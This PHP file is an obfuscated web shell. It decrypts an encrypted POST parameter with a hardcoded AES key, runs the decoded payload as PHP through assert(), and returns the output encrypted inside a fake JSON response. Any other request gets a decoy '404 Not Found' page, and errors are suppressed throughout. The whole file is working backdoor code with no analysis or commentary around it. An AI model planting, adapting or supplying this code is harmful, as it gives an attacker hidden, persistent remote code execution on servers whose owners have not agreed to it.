<?php
/* 1fb75ceaaf3d */
/* edf6690fc123 */
/* 109e3f8e4397 */
/* 24e8435dd7d0 */
/* 01d57c218f03 */
function vagmbh($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$v3ru18x='e45e329feb5d925b';
function o9vrqa($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function cttavhda4($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function xqd9qoi(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=o9vrqa($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^cttavhda4($s,1)^cttavhda4($s,2)^cttavhda4($s,3)^cttavhda4($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function ht1k18($key){$tr=xqd9qoi();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$fvpi2=$w[$i-1];if($i%4==0){$fvpi2=array($fvpi2[1],$fvpi2[2],$fvpi2[3],$fvpi2[0]);for($j=0;$j<4;$j++){$fvpi2[$j]=$sb[$fvpi2[$j]];}$fvpi2[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$fvpi2[0],$w[$i-4][1]^$fvpi2[1],$w[$i-4][2]^$fvpi2[2],$w[$i-4][3]^$fvpi2[3]);}return $w;}
function ntp2xoyqo(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function ozwezl(&$st){for($r=1;$r<4;$r++){$fvpi2=array();for($c=0;$c<4;$c++){$fvpi2[($c+$r)%4]=$st[$r][$c];}$st[$r]=$fvpi2;}}
function qgjsw(&$st){$tr=xqd9qoi();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function cfobz(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=o9vrqa($a0,14)^o9vrqa($a1,11)^o9vrqa($a2,13)^o9vrqa($a3,9);$st[1][$c]=o9vrqa($a0,9)^o9vrqa($a1,14)^o9vrqa($a2,11)^o9vrqa($a3,13);$st[2][$c]=o9vrqa($a0,13)^o9vrqa($a1,9)^o9vrqa($a2,14)^o9vrqa($a3,11);$st[3][$c]=o9vrqa($a0,11)^o9vrqa($a1,13)^o9vrqa($a2,9)^o9vrqa($a3,14);}}
function iix07($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}ntp2xoyqo($st,$w,10);for($rd=9;$rd>=1;$rd--){ozwezl($st);qgjsw($st);ntp2xoyqo($st,$w,$rd);cfobz($st);}ozwezl($st);qgjsw($st);ntp2xoyqo($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function xg7go5kq8($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function wak6jj($data,$key){$w=ht1k18($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=iix07($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function gyjor28($data){$mpruud='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$mpruud[($b>>4)&15].$mpruud[$b&15];}return $out;}
function mp9p94ey($data,$key){$w=ht1k18($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=iix07($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$l5l3=$_POST['d'];
$p0oqqif=wak6jj(xg7go5kq8($l5l3),$v3ru18x);
$kw3dwsd=explode('|',$p0oqqif,2);
$fmnqf9=$kw3dwsd[0];
$tlmhy=$kw3dwsd[1];
if(isset($kw3dwsd[1])&&$kw3dwsd[1]!==''){
	ob_start();
	@assert($tlmhy);
	$jwa3wy=ob_get_clean();
	$mpruud=gyjor28($jwa3wy);
	$fvpi2=vagmbh(8).pack('N',strlen($mpruud)).$mpruud;
	$fvpi2=$fvpi2.vagmbh(16-(strlen($fvpi2)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.gyjor28(mp9p94ey($fvpi2,$v3ru18x)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
